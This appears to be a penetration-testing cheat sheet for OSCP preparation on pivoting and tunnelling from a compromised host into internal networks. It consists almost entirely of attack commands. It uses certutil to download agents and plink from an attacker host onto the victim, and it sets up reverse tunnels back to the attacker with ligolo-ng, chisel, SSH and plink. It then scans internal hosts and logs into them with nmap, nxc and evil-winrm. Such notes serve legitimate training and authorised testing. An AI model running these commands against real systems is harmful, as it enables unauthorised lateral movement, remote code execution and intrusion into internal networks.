
## ⚔️ 🔀 Phase: Pivoting & Tunneling


### [ ] When Do You Need to Pivot?

> [!EXAMPLE]
> **When Do You Need to Pivot?**
>
```
MS01 (192.168.x.101) → needs to reach MS02 (10.10.10.50)
Local service only accessible from victim machine (ss -tlnp shows 127.0.0.1)
Found creds for internal host not directly reachable
AD DC on internal subnet, not directly accessible


```


### [ ] Ligolo-ng (Best for OSCP — Full Network Tunnel)

> [!EXAMPLE]
> **Ligolo-ng (Best for OSCP — Full Network Tunnel)**
>
```
# ── SETUP ────────────────────────────────────────────────────
# 1. Download both binaries from GitHub releases
#    proxy (attacker) + agent (victim)
# https://github.com/nicocha30/ligolo-ng/releases

# 2. Attacker — create tun interface and start proxy:
sudo ip tuntap add user $(whoami) mode tun ligolo
sudo ip link set ligolo up
./proxy -selfcert -laddr 0.0.0.0:11601

# 3. Transfer agent to MS01:
python3 -m http.server 80
# On MS01 Windows:
certutil -urlcache -split -f http://<LHOST>/agent.exe agent.exe
.\agent.exe -connect <LHOST>:11601 -ignore-cert
# On MS01 Linux:
./agent -connect <LHOST>:11601 -ignore-cert

# 4. In ligolo-ng proxy console:
session                              # Select the agent
ifconfig                             # See MS01's network interfaces
                                     # Note internal IPs (e.g. 10.10.10.0/24)

# 5. Start tunnel:
start

# 6. On attacker — add route to internal network:
sudo ip route add 10.10.10.0/24 dev ligolo
# Test: ping 10.10.10.50 (MS02) directly from attacker!

# 7. Now run all tools against MS02 as if it's local:
nmap -sV 10.10.10.50
nxc smb 10.10.10.50 -u user -p pass
evil-winrm -i 10.10.10.50 -u user -p pass

# ── LISTENER (expose victim's internal port to attacker) ──────
# E.g. MS02 has web app on port 80 only accessible locally:
# In ligolo console:
listener_add --addr 0.0.0.0:8080 --to 10.10.10.50:80 --tcp
# Access via: http://127.0.0.1:8080

# ── DOUBLE PIVOT (MS01 → MS02 → MS03) ────────────────────────
# Run second agent on MS02 (after getting shell there):
# Transfer agent to MS02 via ligolo listener:
listener_add --addr 0.0.0.0:11601 --to 127.0.0.1:11601 --tcp
# On MS02:
.\agent.exe -connect <MS01_IP>:11601 -ignore-cert
# Back in ligolo proxy: new session appears → start → add route
sudo ip route add 172.16.0.0/24 dev ligolo

```


### [ ] Chisel (Alternative)

> [!EXAMPLE]
> **Chisel (Alternative)**
>
```
# Attacker (reverse SOCKS server):
./chisel server -p 8888 --reverse

# Victim (reverse SOCKS client):
.\chisel.exe client <LHOST>:8888 R:socks
# Now proxychains points to 127.0.0.1:1080
# /etc/proxychains4.conf: socks5 127.0.0.1 1080

# Use proxychains:
proxychains nmap -sT -Pn 10.10.10.50
proxychains nxc smb 10.10.10.50 -u user -p pass
proxychains evil-winrm -i 10.10.10.50 -u user -p pass

# Specific port forward (victim local port to attacker):
.\chisel.exe client <LHOST>:8888 R:3306:127.0.0.1:3306
# Access 127.0.0.1:3306 on attacker = victim's local MySQL

```


### [ ] SSH Tunneling

> [!EXAMPLE]
> **SSH Tunneling**
>
```
# Local port forward (access remote host's port locally):
ssh -L <LOCAL_PORT>:<INTERNAL_IP>:<INTERNAL_PORT> user@<MS01_IP>
# Example: access MS02's RDP via localhost:
ssh -L 3389:10.10.10.50:3389 user@<MS01_IP>
xfreerdp /v:localhost:3389 /u:user /p:pass

# Dynamic SOCKS (access full internal network):
ssh -D 1080 -N user@<MS01_IP>
# /etc/proxychains4.conf: socks5 127.0.0.1 1080
proxychains nmap -sT -Pn 10.10.10.0/24

# Reverse tunnel (victim calls home, useful when victim can't be reached):
# On victim:
ssh -R 4444:127.0.0.1:4444 attacker@<LHOST>
# Useful: expose victim's local SMB to attacker:
ssh -R 445:127.0.0.1:445 attacker@<LHOST>

```


### [ ] Plink (Windows — when no SSH client)

> [!EXAMPLE]
> **Plink (Windows — when no SSH client)**
>
```
# Download from attacker:
certutil -urlcache -split -f http://<LHOST>/plink.exe plink.exe

# Create reverse tunnel:
cmd /c echo y | .\plink.exe -ssh -l root -pw <SSH_PASS> \
    -R 127.0.0.1:4455:127.0.0.1:445 <LHOST>
# Now attacker's 4455 → victim's 445

```


---

